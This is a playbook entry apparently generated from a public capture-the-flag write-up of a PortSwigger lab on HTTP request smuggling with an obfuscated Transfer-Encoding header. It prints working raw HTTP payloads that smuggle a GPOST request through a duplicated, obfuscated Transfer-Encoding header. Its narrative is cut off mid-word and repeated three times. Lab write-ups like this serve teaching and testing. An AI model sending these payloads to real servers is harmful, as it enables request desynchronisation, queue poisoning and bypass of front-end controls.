# HTTP request smuggling, obfuscating the TE header

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DE53503258C61AFC`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, obfuscating the TE header! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: HTTP request smuggling, obfuscating the TE header! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for HTTP request smuggling, obfuscating the TE header and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran

Documented artifact:
POST / HTTP/1.1
Host: 0a2d00ff037899c8c17fc88600cc00e5.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

65
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 20
smuggled=yes
0

### exploitation: Exploitation (command 2)

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran

Documented artifact:
Transfer-Encoding: chunked
Transfer-encoding: x

### exploitation: Exploitation (command 3)

Home page: Burp Suite HTTP history: We can send this request to Burp Suite's Repeater and try to smuggle a GPOST method request: To do so, change the request method to POST: Then, we can add a header called Transfer-Encoding: After that, we can try to smuggle a TE.CL (Front-end uses Transfer-Encoding, back-end uses Content-Length) request: Hmm... HTTP status 500 Internal Server Error. Maybe both front-end and back-end uses Transfer-Encoding header (TE.TE)? To test this, we can obfuscate the Tran

Documented artifact:
POST / HTTP/1.1
Host: 0a2d00ff037899c8c17fc88600cc00e5.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked
Transfer-encoding: x

65
GPOST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

smuggled=yes
0

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/HTTP-Request-Smuggling/Smuggling-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
